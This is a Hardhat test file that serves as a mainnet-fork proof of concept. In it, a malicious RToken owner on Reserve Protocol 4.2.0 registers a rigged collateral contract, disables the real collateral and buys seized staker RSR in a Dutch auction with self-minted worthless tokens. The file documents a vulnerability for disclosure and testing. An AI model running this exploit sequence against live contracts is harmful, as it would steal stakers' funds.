import hre, { ethers } from 'hardhat'
import { reset } from '@nomicfoundation/hardhat-network-helpers'
import { SignerWithAddress } from '@nomiclabs/hardhat-ethers/signers'
import { expect } from 'chai'
import { BigNumber, ContractFactory } from 'ethers'
import { forkRpcs } from '#/utils/fork'
import { whileImpersonating } from '#/utils/impersonation'
import { IConfig, IImplementations } from '#/common/configuration'
import { bn, fp } from '#/common/numbers'
import { CollateralStatus, ZERO_ADDRESS } from '#/common/constants'
import forkBlockNumber from './integration/fork-block-numbers'
import {
  ERC20Mock,
  EvilCollateral,
  DeployerP1,
  TestIAssetRegistry,
  TestIBackingManager,
  TestIBasketHandler,
  TestIMain,
  TestIRToken,
  TestIStRSR,
  DutchTrade,
} from '../typechain'

/**
 * MAINNET FORK POC
 * -----------------
 * Same attack as test/PoC-RSR-Extraction.test.ts, but:
 *   1. Deployed through a fresh DeployerP1/implementation set compiled from
 *      this exact rc-4.2.0 checkout (mirrors how test/integration/
 *      UpgradeToR4WithRegistries.test.ts stands up "R4" for upgrade testing
 *      -- there is, as of this fork block, no 4.2.0 Deployer *already* live
 *      on mainnet to call directly; see note below), wired to the REAL
 *      mainnet RSR token and RsrAsset address rather than a mock.
 *   2. Funded with REAL RSR, pulled via impersonation from eUSD's actual
 *      deployed StRSR proxy (not its shared implementation contract, which
 *      holds no balance) -- a large, real, documented RSR balance rather
 *      than a guessed whale address. This only affects this ephemeral local
 *      fork; it has no effect on mainnet or on real eUSD stakers.
 *
 * Purpose: confirm the local-mock PoC's result isn't an artifact of
 * ERC20Mock/ChainlinkMock plumbing -- that it reproduces once the attacker's
 * own RToken instance is wired to the real, live RSR token and a real Gnosis
 * EasyAuction address on a forked copy of mainnet state.
 *
 * SEVERITY NOTE: as of this archive's snapshot, 4.2.0 is NOT yet the live
 * version backing any deployed RToken (see UpgradeToR4WithRegistries.test.ts,
 * which exists specifically to test *upgrading into* 4.2.0 from today's live
 * 3.4.0). So today, no existing RToken is directly exposed via a live 4.2.0
 * DeployerP1. The exposure this fork test demonstrates is prospective: once
 * a 4.2.0 Deployer is live, anyone can call it permissionlessly and reach
 * this state. Confirm against current mainnet state before relying on this
 * characterization, since it may have changed since this archive was taken.
 *
 * REQUIRES: MAINNET_RPC_URL or ALCHEMY_MAINNET_RPC_URL set in .env (any
 * Alchemy/Infura free-tier key works). Not run by default -- see the bottom
 * of this file for how to invoke it on its own.
 */

const RSR_ADDRESS = '0x320623b8E4fF03373931769A31Fc52A4E78B5d70'
const RSR_ASSET_ADDRESS = '0x591529f039Ba48C3bEAc5090e30ceDDcb41D0EaA' // 3.4.0 RsrAsset
const GNOSIS_EASY_AUCTION = '0x0b7fFc1f4AD541A4Ed16b40D8c37f0929158D101'
// eUSD's actual deployed StRSR PROXY (holds real staked RSR) -- NOT the
// shared 3.4.0 StRSR implementation contract, which has no balance.
const RSR_WHALE = '0x18ba6e33ceb80f077DEb9260c9111e62f21aE7B8'

describe('[FORK] PoC: malicious RToken owner extracts staker RSR on mainnet fork', () => {
  let owner: SignerWithAddress
  let staker: SignerWithAddress
  let attacker: SignerWithAddress

  let deployer: DeployerP1
  let rsr: ERC20Mock // typed as ERC20Mock purely for the balanceOf/transfer/approve ABI surface
  let assetRegistry: TestIAssetRegistry
  let backingManager: TestIBackingManager
  let basketHandler: TestIBasketHandler
  let rToken: TestIRToken
  let stRSR: TestIStRSR

  let goodToken: ERC20Mock
  let goodColl: EvilCollateral
  let evilToken: ERC20Mock
  let evilColl: EvilCollateral

  const STAKE_AMOUNT = fp('100000')
  const ISSUE_AMOUNT = fp('1000000')

  before(async () => {
    await reset(forkRpcs.mainnet, forkBlockNumber.default)
    ;[owner, staker, attacker] = await ethers.getSigners()

    // === Stand up a fresh 4.2.0 implementation set + Deployer, wired to the
    // real mainnet RSR token. Mirrors UpgradeToR4WithRegistries.test.ts's
    // "Setup R4 Implementations & Deployer" block. ===
    const TradingLibFactory = await ethers.getContractFactory('RecollateralizationLibP1')
    const BasketLibFactory = await ethers.getContractFactory('BasketLibP1')
    const tradingLib = await TradingLibFactory.deploy()
    const basketLib = await BasketLibFactory.deploy()

    const MainFactory = await ethers.getContractFactory('MainP1')
    const RTokenFactory = await ethers.getContractFactory('RTokenP1')
    const FurnaceFactory = await ethers.getContractFactory('FurnaceP1')
    const RevenueTraderFactory = await ethers.getContractFactory('RevenueTraderP1')
    const BackingManagerFactory = await ethers.getContractFactory('BackingManagerP1', {
      libraries: { RecollateralizationLibP1: tradingLib.address },
    })
    const AssetRegistryFactory = await ethers.getContractFactory('AssetRegistryP1')
    const BasketHandlerFactory = await ethers.getContractFactory('BasketHandlerP1', {
      libraries: { BasketLibP1: basketLib.address },
    })
    const DistributorFactory = await ethers.getContractFactory('DistributorP1')
    const BrokerFactory = await ethers.getContractFactory('BrokerP1')
    const GnosisTradeFactory = await ethers.getContractFactory('GnosisTrade')
    const DutchTradeFactory = await ethers.getContractFactory('DutchTrade')
    const StRSRFactory = await ethers.getContractFactory('StRSRP1Votes')
    const RevenueTrader = await RevenueTraderFactory.deploy()

    const implementations: IImplementations = {
      main: (await MainFactory.deploy()).address,
      components: {
        assetRegistry: (await AssetRegistryFactory.deploy()).address,
        basketHandler: (await BasketHandlerFactory.deploy()).address,
        distributor: (await DistributorFactory.deploy()).address,
        broker: (await BrokerFactory.deploy()).address,
        backingManager: (await BackingManagerFactory.deploy()).address,
        furnace: (await FurnaceFactory.deploy()).address,
        rToken: (await RTokenFactory.deploy()).address,
        rsrTrader: RevenueTrader.address,
        rTokenTrader: RevenueTrader.address,
        stRSR: (await StRSRFactory.deploy()).address,
      },
      trading: {
        gnosisTrade: (await GnosisTradeFactory.deploy(GNOSIS_EASY_AUCTION)).address,
        dutchTrade: (await DutchTradeFactory.deploy()).address,
      },
    }

    const DeployerFactory = await ethers.getContractFactory('DeployerP1')
    deployer = <DeployerP1>(
      await DeployerFactory.deploy(RSR_ADDRESS, RSR_ASSET_ADDRESS, implementations)
    )

    rsr = <ERC20Mock>await ethers.getContractAt('ERC20Mock', RSR_ADDRESS)

    // === Attacker deploys their own RToken instance, as anyone can. Leaves
    // every registry at ZERO_ADDRESS -- the natural default for someone who
    // isn't trying to opt into any governance-run allowlist. ===
    const config: IConfig = {
      dist: { rTokenDist: bn(4000), rsrDist: bn(6000) },
      minTradeVolume: fp('1e-2'),
      rTokenMaxTradeVolume: fp('1e6'),
      shortFreeze: bn('259200'),
      longFreeze: bn('2592000'),
      rewardRatio: bn('89139297916'),
      unstakingDelay: bn('1209600'),
      withdrawalLeak: fp('0'),
      warmupPeriod: bn('60'),
      reweightable: false,
      enableIssuancePremium: true,
      tradingDelay: bn('0'),
      batchAuctionLength: bn('900'),
      dutchAuctionLength: bn('1800'),
      backingBuffer: fp('0.0001'),
      maxTradeSlippage: fp('0.01'),
      issuanceThrottle: { amtRate: fp('1e6'), pctRate: fp('0.05') },
      redemptionThrottle: { amtRate: fp('2e6'), pctRate: fp('0.1') },
    }

    const receipt = await (
      await deployer.deploy('Attacker RToken', 'EVILR', 'mandate', owner.address, config, {
        assetPluginRegistry: ZERO_ADDRESS,
        daoFeeRegistry: ZERO_ADDRESS,
        versionRegistry: ZERO_ADDRESS,
        trustedFillerRegistry: ZERO_ADDRESS,
      })
    ).wait()
    const createdEvent = receipt.events?.find((e) => e.event === 'RTokenCreated')
    if (!createdEvent?.args) throw new Error('RTokenCreated event not found in deploy() receipt')
    const main: TestIMain = <TestIMain>(
      await ethers.getContractAt('TestIMain', createdEvent.args.main)
    )

    assetRegistry = <TestIAssetRegistry>(
      await ethers.getContractAt('IAssetRegistry', await main.assetRegistry())
    )
    backingManager = <TestIBackingManager>(
      await ethers.getContractAt('TestIBackingManager', await main.backingManager())
    )
    basketHandler = <TestIBasketHandler>(
      await ethers.getContractAt('TestIBasketHandler', await main.basketHandler())
    )
    rToken = <TestIRToken>await ethers.getContractAt('TestIRToken', await main.rToken())
    stRSR = <TestIStRSR>await ethers.getContractAt('TestIStRSR', await main.stRSR())

    // === Same EvilCollateral-based basket setup as the local PoC ===
    const ERC20Factory: ContractFactory = await ethers.getContractFactory('ERC20Mock')
    const EvilCollFactory: ContractFactory = await ethers.getContractFactory('EvilCollateral')

    goodToken = <ERC20Mock>await ERC20Factory.deploy('Good Token', 'GOOD')
    goodColl = <EvilCollateral>(
      await EvilCollFactory.deploy(
        goodToken.address,
        ethers.utils.formatBytes32String('USD'),
        fp('1e6')
      )
    )
    await assetRegistry.connect(owner).register(goodColl.address)
    await basketHandler.connect(owner).setPrimeBasket([goodToken.address], [fp('1')])
    await basketHandler.connect(owner).refreshBasket()

    evilToken = <ERC20Mock>await ERC20Factory.deploy('Evil Backup Token', 'EVIL')
    evilColl = <EvilCollateral>(
      await EvilCollFactory.deploy(
        evilToken.address,
        ethers.utils.formatBytes32String('USD'),
        fp('1e6')
      )
    )
    await assetRegistry.connect(owner).register(evilColl.address)
    await basketHandler
      .connect(owner)
      .setBackupConfig(ethers.utils.formatBytes32String('USD'), 1, [evilToken.address])

    // === Fund `staker` with REAL RSR, impersonating eUSD's real StRSR proxy
    // (a large, documented, real balance) rather than minting a mock ===
    await whileImpersonating(hre, RSR_WHALE, async (signer) => {
      await rsr.connect(signer).transfer(staker.address, STAKE_AMOUNT)
    })
    await rsr.connect(staker).approve(stRSR.address, STAKE_AMOUNT)
    await stRSR.connect(staker).stake(STAKE_AMOUNT)

    await goodToken.connect(owner).mint(owner.address, ISSUE_AMOUNT)
    await goodToken.connect(owner).approve(rToken.address, ISSUE_AMOUNT)

    // BasketHandlerP1 enforces its configured warmupPeriod (60 seconds here)
    // after transitioning from DISABLED to SOUND in refreshBasket().
    // ThrottleLib also starts with zero available issuance: amtRate is an
    // hourly limit, so a full ISSUE_AMOUNT requires one full hour to accrue.
    // Waiting for both constraints avoids weakening the configured throttle.
    await ethers.provider.send('evm_increaseTime', [3601])
    await ethers.provider.send('evm_mine', [])
    expect(await basketHandler.status()).to.equal(CollateralStatus.SOUND)
    expect(await basketHandler.isReady()).to.equal(true)

    await rToken.connect(owner).issue(ISSUE_AMOUNT)
  })

  it('reproduces the RSR extraction against real RSR and freshly-deployed 4.2.0 bytecode', async () => {
    const stRSRRateBefore = await stRSR.exchangeRate()
    const attackerRsrBefore: BigNumber = await rsr.balanceOf(attacker.address)

    await goodColl.setStatus(CollateralStatus.DISABLED)
    await goodColl.setPrice(0, 0)

    await evilColl.setPrice(fp('1000'), fp('1000'))

    await basketHandler.refreshBasket()
    await assetRegistry.refresh()
    await ethers.provider.send('evm_increaseTime', [61])
    await ethers.provider.send('evm_mine', [])
    expect(await basketHandler.isReady()).to.equal(true)

    await backingManager.rebalance(0) // TradeKind.DUTCH_AUCTION

    const tradeAddr = await backingManager.trades(rsr.address)
    expect(tradeAddr).to.not.equal(ZERO_ADDRESS)
    const trade = <DutchTrade>await ethers.getContractAt('DutchTrade', tradeAddr)

    const stRSRRateAfterSeizure = await stRSR.exchangeRate()
    expect(stRSRRateAfterSeizure).to.be.lt(stRSRRateBefore)

    await ethers.provider.send('evm_increaseTime', [1750])
    await ethers.provider.send('evm_mine', [])

    const amountIn = await trade.bidAmount(
      await ethers.provider.getBlock('latest').then((b) => b.timestamp)
    )
    await evilToken.connect(attacker).mint(attacker.address, amountIn)
    await evilToken.connect(attacker).approve(trade.address, amountIn)
    await trade.connect(attacker).bid()

    expect(await rsr.balanceOf(attacker.address)).to.be.gt(attackerRsrBefore)
    expect(await stRSR.exchangeRate()).to.be.lt(stRSRRateBefore)
  })
})

/**
 * To run only this file (it's slow and needs an RPC key, so it's kept out of
 * the default `yarn test:integration` sweep unless you want it there):
 *
 *   MAINNET_RPC_URL=<your Alchemy/Infura URL> \
 *     yarn hardhat test test/integration/PoC-RSR-Extraction-Fork.test.ts
 */
